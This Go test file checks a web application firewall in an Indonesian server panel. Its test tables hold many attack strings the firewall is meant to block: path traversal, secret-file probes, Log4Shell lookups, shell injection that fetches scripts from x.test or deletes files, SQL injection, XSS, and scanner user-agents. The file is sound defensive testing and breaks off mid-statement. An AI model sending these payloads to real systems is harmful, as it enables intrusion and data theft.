package main

import (
	"bufio"
	"context"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"net/url"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"
)

const (
	hostToko  = "toko.contoh-toko.com"
	hostBebas = "bebas.contoh-toko.com"
	hostPanel = "panel.contoh-toko.com"
)

type ujiWAF struct {
	*testing.T
	p    *Panel
	s    *httptest.Server
	kini time.Time
}

func portDari(tb testing.TB, s *httptest.Server) int {
	tb.Helper()
	x, err := url.Parse(s.URL)
	if err != nil {
		tb.Fatal(err)
	}
	n, _ := strconv.Atoi(x.Port())
	return n
}

// panelWAF memberi panel dengan tiga alamat publik: toko (dilindungi), bebas (dikecualikan), dan panel sendiri.
func panelWAF(tb testing.TB, port, portBebas int) *Panel {
	tb.Helper()
	d := tb.TempDir()
	p, err := buatPanel(d, buatDemo().alat(d))
	if err != nil {
		tb.Fatal(err)
	}
	if err := p.simpan.Ubah(func(d *Data) error {
		d.ModulNyala = []string{"waf"}
		d.WAF = &SetelanWAF{Mode: "blokir", Batas: 6000, Kecuali: []string{hostBebas}}
		d.Cloudflare = &AkunCloudflare{Alamat: []AlamatPublik{{Host: hostToko, Tujuan: "aplikasi", Nama: "toko", Port: port},
			{Host: hostBebas, Tujuan: "port", Port: portBebas}, {Host: hostPanel, Tujuan: "panel"}}}
		return nil
	}); err != nil {
		tb.Fatal(err)
	}
	return p
}

func buatUjiWAF(t *testing.T, atas http.HandlerFunc) *ujiWAF {
	t.Helper()
	if atas == nil {
		atas = func(w http.ResponseWriter, r *http.Request) { _, _ = io.WriteString(w, "toko "+r.RequestURI) }
	}
	a := httptest.NewServer(atas)
	b := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { _, _ = io.WriteString(w, "bebas "+r.RequestURI) }))
	x := &ujiWAF{T: t, p: panelWAF(t, portDari(t, a), portDari(t, b)), kini: time.Now()}
	x.p.waf.jam = func() time.Time { return x.kini }
	x.p.waf.sejak = x.kini
	x.s = httptest.NewServer(x.p.pintuWAF())
	t.Cleanup(func() { x.s.Close(); a.Close(); b.Close() })
	return x
}

func (x *ujiWAF) ubah(f func(*Data)) {
	x.Helper()
	if err := x.p.simpan.Ubah(func(d *Data) error { f(d); return nil }); err != nil {
		x.Fatal(err)
	}
}

// kirim menulis alamatnya apa adanya, karena http.Client merapikan ../ dan tanda persen.
func (x *ujiWAF) kirim(metode, host, alamat, ip string, tajuk ...string) (*http.Response, string) {
	x.Helper()
	c, err := net.Dial("tcp", x.s.Listener.Addr().String())
	if err != nil {
		x.Fatal(err)
	}
	defer c.Close()
	_ = c.SetDeadline(time.Now().Add(20 * time.Second))
	s := metode + " " + alamat + " HTTP/1.1\r\nHost: " + host + "\r\nConnection: close\r\n"
	if ip != "" {
		s += "CF-Connecting-IP: " + ip + "\r\n"
	}
	for _, h := range tajuk {
		s += h + "\r\n"
	}
	if _, err := io.WriteString(c, s+"\r\n"); err != nil {
		x.Fatal(err)
	}
	r, err := http.ReadResponse(bufio.NewReader(c), &http.Request{Method: metode})
	if err != nil {
		x.Fatalf("%s %s: %v", metode, alamat, err)
	}
	defer r.Body.Close()
	b, _ := io.ReadAll(r.Body)
	return r, string(b)
}

func TestWAFArah(t *testing.T) {
	t.Parallel()
	x := buatUjiWAF(t, nil)
	sementara := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { _, _ = io.WriteString(w, "sementara "+r.Host) }))
	defer sementara.Close()
	jahat := "/.env"

	for _, q := range []struct {
		host   string
		status int
		isi    string
	}{{hostToko, 200, "toko /a?b=1"}, {strings.ToUpper(hostToko) + ":443", 200, "toko /a?b=1"}, {hostBebas, 200, "bebas /a?b=1"},
		{hostPanel, 404, ""}, {"lain.contoh.com", 404, ""}} {
		if r, isi := x.kirim("GET", q.host, "/a?b=1", "198.51.100.1"); r.StatusCode != q.status || q.isi != "" && isi != q.isi {
			t.Errorf("%s: %d %s", q.host, r.StatusCode, isi)
		}
	}
	// Alamat sementara menampung nama yang tidak dikenal, kecuali kalau yang dibuka panel.
	x.ubah(func(d *Data) { d.Cepat = &AlamatPublik{Tujuan: "port", Port: portDari(t, sementara)} })
	if r, isi := x.kirim("GET", "acak.trycloudflare.com", "/", ""); r.StatusCode != 200 || isi != "sementara acak.trycloudflare.com" {
		t.Errorf("%d %s", r.StatusCode, isi)
	}
	if r, _ := x.kirim("GET", "acak.trycloudflare.com", jahat, ""); r.StatusCode != 403 {
		t.Errorf("alamat sementara juga diperiksa: %d", r.StatusCode)
	}
	if r, _ := x.kirim("GET", hostPanel, "/", ""); r.StatusCode != 404 {
		t.Errorf("alamat panel tidak boleh jatuh ke alamat sementara: %d", r.StatusCode)
	}
	x.ubah(func(d *Data) { d.Cepat = &AlamatPublik{Tujuan: "panel"} })
	if r, _ := x.kirim("GET", "acak.trycloudflare.com", "/", ""); r.StatusCode != 404 {
		t.Errorf("%d", r.StatusCode)
	}

	// Yang dikecualikan dan bagian yang mati tidak diperiksa sama sekali.
	sebelum, _ := x.p.waf.angka()
	if r, isi := x.kirim("GET", hostBebas, jahat, ""); r.StatusCode != 200 || isi != "bebas "+jahat {
		t.Errorf("%d %s", r.StatusCode, isi)
	}
	if r, _ := x.kirim("GET", hostToko, jahat, ""); r.StatusCode != 403 {
		t.Errorf("%d", r.StatusCode)
	}
	x.ubah(func(d *Data) { d.ModulNyala = nil })
	if r, isi := x.kirim("GET", hostToko, jahat, ""); r.StatusCode != 200 || isi != "toko "+jahat {
		t.Errorf("bagian yang mati harus meneruskan: %d %s", r.StatusCode, isi)
	}
	if n, _ := x.p.waf.angka(); n != sebelum+1 {
		t.Errorf("diperiksa %d, mestinya %d", n, sebelum+1)
	}
}

func TestLewatWAF(t *testing.T) {
	t.Parallel()
	p := panelWAF(t, 3000, 3001)
	a := p.simpan.Lihat().Cloudflare.Alamat
	if !p.lewatWAF(a[0]) || p.lewatWAF(a[1]) || p.lewatWAF(a[2]) || !p.lewatWAF(AlamatPublik{Tujuan: "container", Nama: "situs", Port: 8080}) {
		t.Error("aplikasi dan container lewat WAF, yang dikecualikan dan panel tidak")
	}
	if p.layananAlamat(a[0]) != "http://127.0.0.1:8087" || p.layananAlamat(a[1]) != "http://127.0.0.1:3001" || p.layananAlamat(a[2]) != "unix:"+SoketTunnel {
		t.Error(p.layananAlamat(a[0]), p.layananAlamat(a[1]), p.layananAlamat(a[2]))
	}
	_ = p.simpan.Ubah(func(d *Data) error { d.WAF = nil; return nil })
	if !p.lewatWAF(a[1]) {
		t.Error("tanpa setelan semuanya dilindungi")
	}
	_ = p.simpan.Ubah(func(d *Data) error { d.ModulNyala = nil; return nil })
	if p.lewatWAF(a[0]) {
		t.Error("bagian yang mati tidak dilewati")
	}
}

var tolakWAF = map[string][]string{
	aturanRahasia: {"/.env", "/app/.env", "/.env.production", "/.env.bak", "/%2eenv", "/.ENV", "/.git/config", "/.git/HEAD", "/.git", "/.aws/credentials", "/.ssh/authorized_keys",
		"/id_rsa", "/backup/id_rsa.pub", "/.svn/entries", "/.htpasswd", "/wp-config.php.bak", "/wp-config.php~", "/.git-credentials", "//.env", "/%252eenv"},
	aturanNaik: {"/../etc/hosts", "/a/../../b", "/a/..", "/..%2f..%2fetc", "/a/%2e%2e/b", "/%2E%2E%2Fb", "/a/%252e%252e%252fb", "/a/%252e%252e/b", "/..%5c..%5cwindows",
		"/a/..;/manager", "/%c0%ae%c0%ae/x", "/lihat?berkas=../../rahasia.txt", "/lihat?berkas=..%2F..%2Frahasia", "/lihat?berkas=%252e%252e%252f%252e%252e%252fx", "/lihat?berkas=..%5C..%5Cwin.ini", "/lihat?berkas=%%32%65%%32%65/%%32%65%%32%65/x"},
	aturanNol: {"/a%00.php", "/lihat?x=a%00", "/lihat?x=a%2500.jpg"},
	aturanCelah: {"/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "/_ignition/execute-solution", "/${jndi:ldap://x.test/a}", "/?x=$%7Bjndi:ldap://x.test/a%7D",
		"/?x=${${lower:j}ndi:ldap://x.test}", "/?x=%24%7BJNDI%3Adns%3A%2F%2Fx.test%7D", "/?x=php://input", "/index.php?s=index/invokefunction&function=call_user_func_array&vars[0]=md5"},
	aturanShell: {"/?x=1;cat%20/etc/passwd", "/?x=1;cat+/tmp/a", "/?x=$(id)", "/?x=%60id%60", "/?x=$(+curl+http://x.test/a)", "/?x=%60wget%20http://x.test/a%60", "/?x=$(sleep+5)", "/?berkas=/etc/passwd", "/?x=a%7Ccat%20/tmp/x", "/?x=1;wget+http://x.test/a.sh", "/?x=;%20rm%20-rf%20/tmp"},
	aturanSQL: {"/?id=1+union+select+1,2", "/?id=1%20UNION%20ALL%20SELECT%201", "/?id=1/**/union/**/select/**/1", "/?id=1+union++%0aselect+1", "/?id=1+and+sleep(5)", "/?id=benchmark(5000000,md5(1))",
		"/?q=information_schema.tables", "/?u=admin'+or+'1'='1", "/?u=%27%20OR%20%271%27%3D%271", "/?u='+or+1=1", "/?id=1;drop+table+users", "/?id=1%2520union%2520select%25201"},
	aturanSkrip:  {"/?q=<script>alert(1)</script>", "/?q=%3CScRiPt%3E", "/?u=javascript:alert(1)", "/?q=%3Cimg%20src=x%20onerror=alert(1)%3E", "/?q=%22onerror=alert(1)", "/?q=onerror=alert(1)", "/?q=%253Cscript%253E"},
	aturanMetode: nil,
}

func TestWAFMenolak(t *testing.T) {
	t.Parallel()
	x := buatUjiWAF(t, func(w http.ResponseWriter, r *http.Request) {
		t.Errorf("sampai ke aplikasi: %s %s %v", r.Method, r.RequestURI, r.Header)
	})
	n := 0
	cek := func(aturan string, status int, metode, alamat string, tajuk ...string) {
		t.Helper()
		n++
		r, isi := x.kirim(metode, hostToko, alamat, fmt.Sprintf("198.51.%d.%d", n/250, n%250+1), tajuk...)
		l := x.p.waf.terakhir()
		if r.StatusCode != status || len(l) == 0 || l[0].Aturan != aturan || l[0].Tindakan != "ditolak" || l[0].Host != hostToko {
			t.Errorf("%s %s %v: %d %+v", metode, alamat, tajuk, r.StatusCode, l[:min(1, len(l))])
		} else if strings.Contains(l[0].Jalur, "?") || strings.Contains(isi, aturan) {
			t.Errorf("isian atau nama aturan bocor: %q %q", l[0].Jalur, isi)
		}
	}
	for aturan, l := range tolakWAF {
		for _, a := range l {
			cek(aturan, 403, "GET", a)
		}
	}
	for _, m := range []string{"TRACE", "TRACK"} {
		cek(aturanMetode, 405, m, "/")
	}
	cek(aturanPanjang, 414, "GET", "/?x="+strings.Repeat("a", maksAlamatURL))
	for _, h := range []string{"sqlmap/1.8#stable", "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org)", "Nikto/2.5", "masscan/1.3", "Mozilla/5.0 zgrab/0.x", "Nuclei - Open-source project",
		"WPScan v3.8", "DirBuster-1.0", "gobuster/3.6", "Acunetix Web Vulnerability Scanner"} {
		cek(aturanPemindai, 403, "GET", "/", "User-Agent: "+h)
	}
	for _, h := range []string{"User-Agent: ${jndi:ldap://x.test/a}", "X-Api-Version: ${JNDI:dns://x.test}", "Referer: https://a.test/${${lower:j}ndi:x}", "X-Uji: () { :;}; echo a",
		"X-Uji: " + strings.Repeat("${a}", 1023) + "xx${jndi:ldap://x.test}", "X-Uji: ${" + strings.Repeat("a", 9000) + "${jndi:x}"} {
		cek(aturanCelah, 403, "GET", "/", h)
	}
}

func TestWAFMeloloskan(t *testing.T) {
	t.Parallel()
	x := buatUjiWAF(t, nil)
	x.ubah(func(d *Data) { d.WAF.Batas = 6000 })
	l := []string{
		"/", "/blog/union-select-tutorial", "/search?q=sleep+better", "/files/..hidden", "/files/a..b/c", "/baca/lalu.../akhir", "/wp-login.php", "/wp-admin/admin-ajax.php?action=heartbeat", "/admin", "/phpmyadmin/",
		"/.well-known/acme-challenge/abc_DEF-123", "/.well-known/security.txt", "/.envelope", "/.environment/a", "/env", "/.env.example", "/orang/proyek.git/info/refs?service=git-upload-pack", "/.github/workflows/a.yml", "/.gitignore", "/blog/id_rsa-dijelaskan",
		"/docs/sql/information_schema", "/cari?q=select+a+union+member", "/cari?q=O'Reilly+or+O'Brien", "/cari?q=benchmark+cpu+(2026)", "/cari?q=5+%3C+6+%26+7+%3E+3", "/cari?q=100%25+asli",
		"/cari?q=%F0%9F%98%80+caf%C3%A9", "/masuk?kembali=https%3A%2F%2Ftoko.contoh.com%2Fa%3Fx%3D1%2526y%253D2", "/masuk?kembali=../beranda", "/api?filter[harga][$gte]=10&urut=-harga", "/a?onerror=lanjut&tidak_onload=1", "/cari?q=$(document).ready", "/cari?q=tanda+%60petik%60+miring", "/cari?q=$(identitas)+%60lsb%60", "/a?langkah=wait...&lalu=../",
		"/gambar/foto%20liburan%20(1).jpg", "/a%2Fb/c", "/harga/$100", "/a;v=1.2/b", "/api?json=%7B%22a%22%3A%5B1%2C2%5D%2C%22b%22%3A%22x%3By%22%7D", "/a?token=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.abc-_def", "/kursus/javascript:dasar", "/a?q=linux;+cat+dan+curl", "/masuk?state=" + strings.Repeat("aB3-_", 700),
		"/cari?q=\"kopi\"+or+\"teh\"", "/cari?q=C%23+%26+C%2B%2B", "/a?b=%zz&c=100%", "/_next/static/chunks/app-1.js", "/@fs/a.ts?import&t=1",
	}
	if len(l) < 25 {
		t.Fatal("contohnya kurang")
	}
	for i, a := range l {
		if r, isi := x.kirim("GET", hostToko, a, fmt.Sprintf("203.0.113.%d", i%200+1)); r.StatusCode != 200 || isi != "toko "+a {
			t.Errorf("%s: %d %s %+v", a, r.StatusCode, isi, x.p.waf.terakhir()[:min(1, len(x.p.waf.terakhir()))])
		}
	}
	for _, h := range []string{"Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkJ1ZGkifQ.c2VidWFoLXRhbmRhLXRhbmdhbg",
		"User-Agent: Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0 Mobile Safari/537.36", "User-Agent: OpenMapClient/2.1", "User-Agent: curl/8.9", "User-Agent: Googlebot/2.1 (+http://www.google.com/bot.html)",
		"Cookie: harga=$10; tema={gelap}; a=${b}; sesi=" + strings.Repeat("x", 6000), "Referer: https://cari.test/?q=union+select+<script>", "Accept: */*", "If-None-Match: W/\"../..\"", "X-Uji: (){}"} {
		if r, isi := x.kirim("GET", hostToko, "/", "203.0.113.250", h); r.StatusCode != 200 {
			t.Errorf("%s: %d %s %+v", potong(h, 80), r.StatusCode, isi, x.p.waf.terakhir()[0])
		}
	}
	for _, m := range []string{"HEAD", "POST", "PUT", "PATCH", "DELETE", "OPTIONS", "PROPFIND"} {
		if r, _ := x.kirim(m, hostToko, "/", "203.0.113.251", "Content-Length: 0"); r.StatusCode != 200 {
			t.Errorf("%s: %d", m, r.StatusCode)
		}
	}
	if _, n := x.p.waf.angka(); n != 0 {
		t.Errorf("%d ditolak", n)
	}
}

func TestWAFBatas(t *testing.T) {
	t.Parallel()
	x := buatUjiWAF(t, nil)
	x.ubah(func(d *Data) { d.WAF.Batas = 30 })
	minta := func(ip string) *http.Response { r, _ := x.kirim("GET", hostToko, "/", ip); return r }
	for i := range 30 {
		if r := minta("198.51.100.7"); r.StatusCode != 200 {
			t.Fatalf("permintaan ke-%d: %d", i+1, r.StatusCode)
		}
	}
	x.kini = x.kini.Add(20*time.Second + time.Millisecond)
	if r := minta("198.51.100.7"); r.StatusCode != 429 || r.Header.Get("Retry-After") != "40" {
		t.Errorf("%d %q", r.StatusCode, r.Header.Get("Retry-After"))
	}
	if r := minta("198.51.100.8"); r.StatusCode != 200 {
		t.Errorf("alamat lain tidak ikut kena: %d", r.StatusCode)
	}
	x.kini = x.kini.Add(40 * time.Second)
	if r := minta("198.51.100.7"); r.StatusCode != 200 {
		t.Errorf("menit berikutnya: %d", r.StatusCode)
	}
	// Satu jaringan IPv6 dihitung bersama, dan IPv4 yang dibungkus IPv6 tetap alamat yang sama.
	for i := range 30 {
		minta(fmt.Sprintf("2001:db8:1:2::%x", i+1))
	}
	if r := minta("2001:db8:1:2:ffff::1"); r.StatusCode != 429 {
		t.Errorf("%d", r.StatusCode)
	}
	if r := minta("2001:db8:1:3::1"); r.StatusCode != 200 {
		t.Errorf("%d", r.StatusCode)
	}
	if ip := ipWAF(&http.Request{Header: http.Header{"Cf-Connecting-Ip": {"::ffff:198.51.100.7"}}}); ip != netip.MustParseAddr("198.51.100.7") {
		t.Error(ip)
	}
	if ip := ipWAF(&http.Request{Header: http.Header{"Cf-Connecting-Ip": {"ngawur"}}, RemoteAddr: "127.0.0.1:99"}); ip != netip.MustParseAddr("127.0.0.1") {
		t.Error(ip)
	}
}

func TestWAFBlokirOtomatis(t *testing.T) {
	t.Parallel()
	x := buatUjiWAF(t, nil)
	minta := func(alamat, ip string) int { r, _ := x.kirim("GET", hostToko, alamat, ip); return r.StatusCode }
	const nakal = "198.51.100.66"
	for range 19 {
		minta("/.env", nakal)
	}
	if s := minta("/", nakal); s != 200 {
		t.Fatalf("19 kali belum diblokir: %d", s)
	}
	// Yang pertama sudah lebih dari 10 menit, jadi yang ke-20 belum cukup.
	x.kini = x.kini.Add(jendelaBlokir + time.Second)
	minta("/.env", nakal)
	if s := minta("/", nakal); s != 200 {
		t.Fatalf("di luar 10 menit: %d", s)
	}
	for range 19 {
		minta("/.env", nakal)
	}
	if s := minta("/", nakal); s != 403 || x.p.waf.terakhir()[0].Aturan != aturanDiblokir {
		t.Fatalf("20 kali harus diblokir: %d", s)
	}
	if s := minta("/", "198.51.100.67"); s != 200 {
		t.Errorf("alamat lain: %d", s)
	}
	x.kini = x.kini.Add(lamaBlokir - time.Second)
	if s := minta("/", nakal); s != 403 {
		t.Errorf("belum satu jam: %d", s)
	}
	x.kini = x.kini.Add(time.Second)
	if s := minta("/", nakal); s != 200 {
		t.Errorf("sudah satu jam: %d", s)
	}
	if minta("/.env", nakal); minta("/", nakal) != 200 {
		t.Error("hitungan harus mulai dari nol lagi setelah blokir berakhir")
	}
	// Tanpa tajuk Cloudflare semua orang tampak sama, jadi tidak boleh diblokir bersama.
	for range 25 {
		minta("/.env", "")
	}
	if s := minta("/", ""); s != 200 {
		t.Errorf("127.0.0.1 tidak diblokir: %d", s)
	}
}

func TestWAFPantau(t *testing.T) {
	t.Parallel()
	x := buatUjiWAF(t, nil)
	x.ubah(func(d *Data) { d.WAF.Mode, d.WAF.Batas = "pantau", 30 })
	for i := range 40 {
		a := "/.env?sandi=jangan-tampil"
		if r, isi := x.kirim("GET", hostToko, a, "198.51.100.9"); r.StatusCode != 200 || isi != "toko "+a {
			t.Fatalf("ke-%d: %d %s", i, r.StatusCode, isi)
		}
	}
	l := x.p.waf.terakhir()
	if len(l) != 40 || l[39].Aturan != aturanRahasia || l[39].Jalur != "/.env" || l[0].Aturan != aturanDiblokir || l[0].Tindakan != "dipantau" || l[0].IP != "198.51.100.9" {
		t.Errorf("%d %+v", len(l), l[0])
	}
	if a, b := x.p.waf.angka(); a != 40 || b != 0 {
		t.Errorf("%d %d", a, b)
	}
}

func TestWAFMeneruskan(t *testing.T) {
	t.Parallel()
	lanjut := make(chan struct{})
	x := buatUjiWAF(t, func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/soket":
			c, b, err := w.(http.Hijacker).Hijack()
			if err != nil {
				return
			}
			defer c.Close()
			_, _ = io.WriteString(c, "HTTP/1.1 101 Switching Protocols\r\nConnection: Upgrade\r\nUpgrade: websocket\r\nSec-WebSocket-Accept: "+r.Header.Get("Sec-WebSocket-Key")+"\r\n\r\n")
			s, _ := b.ReadString('\n')
			_, _ = io.WriteString(c, "balas "+s)
		case "/siaran":
			w.Header().Set("Content-Type", "text/event-stream")
			_, _ = io.WriteString(w, "data: satu\n\n")
			w.(http.Flusher).Flush()
			<-lanjut
			_, _ = io.WriteString(w, "data: dua\n\n")
		case "/unggah":
			b := make([]byte, 4)
			_, _ = io.ReadFull(r.Body, b)
			close(lanjut) // pengirim baru melanjutkan setelah potongan pertama sampai
			n, _ := io.Copy(io.Discard, r.Body)
			_, _ = fmt.Fprint(w, string(b), n)
		case "/tajuk":
			w.Header()["Content-Type"] = nil
			w.Header().Add("Set-Cookie", "a=1")
			w.Header().Add("Set-Cookie", "b=2")
			w.WriteHeader(418)
			_, _ = fmt.Fprintf(w, "%s|%s|%s|%s|%s|%s", r.Host, r.Header.Get("X-Forwarded-For"), r.Header.Get("X-Forwarded-Proto"), r.Header.Get("CF-Connecting-IP"), r.Header.Get("Accept-Encoding"), r.RequestURI)
		}
	})
	c, err := net.Dial("tcp", x.s.Listener.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	_ = c.SetDeadline(time.Now().Add(20 * time.Second))
	_, _ = io.WriteString(c, "GET /soket HTTP/1.1\r\nHost: "+hostToko+"\r\nConnection: Upgrade\r\nUpgrade: websocket\r\nSec-WebSocket-Key: a2FsaW1hdC11amk=\r\n\r\n")
	b := bufio.NewReader(c)
	r, err := http.ReadResponse(b, nil)
	if err != nil || r.StatusCode != 101 || r.Header.Get("Sec-WebSocket-Accept") != "a2FsaW1hdC11amk=" {
		t.Fatalf("%v %+v", err, r)
	}
	_, _ = io.WriteString(c, "halo\n")
	if s, _ := b.ReadString('\n'); s != "balas halo\n" {
		t.Errorf("%q", s)
	}

	minta := func(metode, alamat string, isi io.Reader) *http.Response {
		q, _ := http.NewRequest(metode, x.s.URL+alamat, isi)
		q.Host = hostToko
		q.Header.Set("X-Forwarded-For", "198.51.100.4")
		q.Header.Set("X-Forwarded-Proto", "https")
		q.Header.Set("CF-Connecting-IP", "198.51.100.4")
		q.Header.Set("Accept-Encoding", "br")
		r, err := http.DefaultClient.Do(q)
		if err != nil {
			t.Fatal(err)
		}
		return r
	}
	// Potongan kedua baru dikirim setelah yang pertama diterima. Kalau ditampung dulu, uji ini macet.
	r = minta("GET", "/siaran", nil)
	b = bufio.NewReader(r.Body)
	if s, _ := b.ReadString('\n'); s != "data: satu\n" {
		t.Errorf("%q", s)
	}
	lanjut <- struct{}{}
	if s, _ := io.ReadAll(b); string(s) != "\ndata: dua\n\n" {
		t.Errorf("%q", s)
	}
	r.Body.Close()

	baca, tulis := io.Pipe()
	go func() {
		_, _ = io.WriteString(tulis, "awal")
		<-lanjut
		_, _ = io.WriteString(tulis, strings.Repeat("x", 100000))
		tulis.Close()
	}()
	r = minta("POST", "/unggah", baca)
	if s, _ := io.ReadAll(r.Body); string(s) != "awal100000" {
		t.Errorf("%q", s)
	}
	r.Body.Close()

	r = minta("GET", "/tajuk?a=1;b=%zz&c", nil)
	s, _ := io.ReadAll(r.Body)
	r.Body.Close()
	if string(s) != hostToko+"|198.51.100.4|https|198.51.100.4|br|/tajuk?a=1;b=%zz&c" || r.StatusCode != 418 || len(r.Header["Set-Cookie"]) != 2 || r.Header["Content-Type"] != nil {
		t.Errorf("%d %s %v", r.StatusCode, s, r.Header)
	}

	x.ubah(func(d *Data) { d.Cloudflare.Alamat[0].Port = 1 })
	if r, isi := x.kirim("GET", hostToko, "/", ""); r.StatusCode != 502 || !strings.Contains(isi, "sedang tidak menjawab") {
		t.Errorf("%d %s", r.StatusCode, isi)
	}
}

func TestWAFIngatan(t *testing.T) {
	t.Parallel()
	kini := time.Now()
	w := &keadaanWAF{jam: func() time.Time { return kini }, sejak: kini}
	alamat := func(i int) netip.Addr { return netip.AddrFrom4([4]byte{10, byte(i >> 16), byte(i >> 8), byte(i)}) }
	for i := range maksIngatWAF + 500 {
		w.hitung(alamat(i), 300)
	}
	panjang := func() (n int) {
		for t := w.baru; t != nil; t = t.sesudah {
			n++
		}
		return n
	}
	if len(w.alamat) != maksIngatWAF || panjang() != maksIngatWAF || w.alamat[alamat(0)] != nil || w.alamat[alamat(maksIngatWAF+499)] == nil {
		t.Errorf("%d %d", len(w.alamat), panjang())
	}
	for i := range 3 * maksKejadianWAF / 2 {
		w.catatTolak(alamat(maksIngatWAF), "a", "/"+strconv.Itoa(i), aturanSQL, false)
	}
	l := w.terakhir()
	if len(l) != maksKejadianWAF || l[0].Jalur != "/149" || l[99].Jalur != "/50" {
		t.Errorf("%d %+v", len(l), l[0])
	}
	w.catatTolak(alamat(1), "a", "/"+strings.Repeat("a", 4000), aturanSQL, false)
	if n := len(w.terakhir()[0].Jalur); n > 130 {
		t.Errorf("jalur harus dipendekkan: %d", n)
	}
	// Yang lama diam dibersihkan oleh permintaan berikutnya, yang masih diblokir ditahan sampai masanya habis.
	kini = kini.Add(jendelaBlokir)
	for range maksIngatWAF {
		w.hitung(alamat(1), 1<<30)
	}
	if len(w.alamat) > 2 || w.alamat[alamat(maksIngatWAF)] == nil {
		t.Errorf("sisa %d", len(w.alamat))
	}
	kini = kini.Add(lamaBlokir)
	w.hitung(alamat(1), 300)
	if len(w.alamat) != 1 || panjang() != 1 {
		t.Errorf("sisa %d", len(w.alamat))
	}
}

func TestWAFAPI(t *testing.T) {
	t.Parallel()
	u := buatUji(t)
	lihat := func() map[string]any {
		t.Helper()
		r, isi := u.api("baca", "GET", "/api/v1/waf", nil)
		if r.StatusCode != 200 {
			t.Fatalf("%d %s", r.StatusCode, isi)
		}
		return urai(t, isi)
	}
	if m := lihat(); m["aktif"] != false || m["mode"] != "blokir" || m["batas"] != 300.0 || len(m["kecuali"].([]any)) != 0 || len(m["alamat"].([]any)) != 0 || len(m["terakhir"].([]any)) != 0 {
		t.Errorf("%v", m)
	}
	for _, izin := range []string{"baca", "kelola"} {
		if r, _ := u.api(izin, "PUT", "/api/v1/waf", map[string]any{"mode": "pantau"}); r.StatusCode != 403 {
			t.Errorf("%s: %d", izin, r.StatusCode)
		}
	}
	x := u.sambungCF()
	u.selesai("POST", "/api/v1/aplikasi", map[string]any{"nama": "kasir", "sumber": "web"})
	host := "kasir." + domainUji
	if h := u.selesai("POST", "/api/v1/alamat", map[string]any{"host": host, "tujuan": "aplikasi", "nama": "kasir"}); h.Keadaan != "selesai" {
		t.Fatalf("%+v", h)
	}
	for _, isi := range []map[string]any{{"mode": "mati"}, {"batas": 29}, {"batas": 6001}, {"kecuali": []string{"lain." + domainUji}}, {"kecuali": host}, {"asing": 1}} {
		u.tolak(400, "PUT", "/api/v1/waf", isi, "")
	}
	langsung, lewat := x.aturan()[host], "http://127.0.0.1:"+strconv.Itoa(PortWAF)
	setel := func(isi map[string]any) string {
		t.Helper()
		r, b := u.api("penuh", "PUT", "/api/v1/waf", isi)
		if r.StatusCode != 200 {
			t.Fatalf("%d %s", r.StatusCode, b)
		}
		return b
	}
	if h := u.selesai("POST", "/api/v1/modul", map[string]any{"modul": []string{"waf"}}); h.Keadaan != "selesai" || x.aturan()[host] != lewat {
		t.Fatalf("%+v %v", h, x.aturan())
	}
	if m := lihat(); m["aktif"] != true || fmt.Sprint(m["alamat"]) != "[map[dilindungi:true host:"+host+"]]" {
		t.Errorf("%v", m)
	}
	setel(map[string]any{"batas": 500})
	setel(map[string]any{"mode": "pantau"})
	setel(map[string]any{"kecuali": []string{strings.ToUpper(host), host}})
	if m := lihat(); m["mode"] != "pantau" || m["batas"] != 500.0 || fmt.Sprint(m["kecuali"]) != "["+host+"]" || fmt.Sprint(m["alamat"]) != "[map[dilindungi:false host:"+host+"]]" || x.aturan()[host] != langsung {
		t.Errorf("%v %v", m, x.aturan())
	}
	// Tunnel yang tidak bisa diubah: setelan tetap tersimpan, sisanya ditandai untuk dicoba lagi.
	awan.mu.Lock()
	simpanan := x.tunnel
	x.tunnel = nil
	awan.mu.Unlock()
	if b := setel(map[string]any{"kecuali": []string{}}); !strings.Contains(b, "akan dicoba lagi") || !u.p.simpan.Lihat().Cloudflare.Tertunda {
		t.Errorf("%s", b)
	}
	if m := lihat(); len(m["kecuali"].([]any)) != 0 || fmt.Sprint(m["alamat"]) != "[map[dilindungi:false host:"+host+"]]" {
		t.Errorf("selama tertunda belum boleh disebut dilindungi: %v", m)
	}
	awan.mu.Lock()
	x.tunnel = simpanan
	awan.mu.Unlock()
	if err := u.p.arahkanUlang(contextUji); err != nil || x.aturan()[host] != lewat || fmt.Sprint(lihat()["alamat"]) != "[map[dilindungi:true host:"+host+"]]" {
		t.Errorf("%v %v", err, x.aturan())
	}
	if m := lihat(); m["mode"] != "pantau" || m["batas"] != 500.0 {
		t.Errorf("yang tidak disebut harus tetap: %v", m)
	}
	// Mengganti batas membuka blokir.
	ip := netip.MustParseAddr("198.51.100.3")
	for range tolakanBlokir {
		u.p.waf.catatTolak(ip, host, "/", aturanSQL, false)
	}
	if a, _, _ := u.p.waf.hitung(ip, 300); a != aturanDiblokir {
		t.Error(a)
	}
	setel(map[string]any{"batas": 600})
	if a, _, _ := u.p.waf.hitung(ip, 300); a != "" {
		t.Error(a)
	}
	if s := u.p.rinciWAF(); s != "20 dari 2 permintaan ditolak sejak panel menyala. Sekarang hanya memantau" {
		t.Error(s)
	}
	if ribuanWAF(0) != "0" || ribuanWAF(999) != "999" || ribuanWAF(3400) != "3.400" || ribuanWAF(1234567) != "1.234.567" {
		t.Error("angka ribuan salah")
	}
}

func TestLayaniWAF(t *testing.T) {
	t.Parallel()
	p := panelWAF(t, 1, 1)
	if p.wafSiap() != nil {
		t.Error("yang tidak pernah dijalankan (demo) tidak punya masalah")
	}
	l, err := net.Listen("tcp4", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	p.waf.port = l.Addr().(*net.TCPAddr).Port
	ctx, batal := context.WithCancel(context.Background())
	defer batal()
	if err := p.layaniWAF(ctx); err == nil || statusGalat(p.wafSiap()) != 409 || !strings.Contains(p.rinciWAF(), "dipakai program lain") {
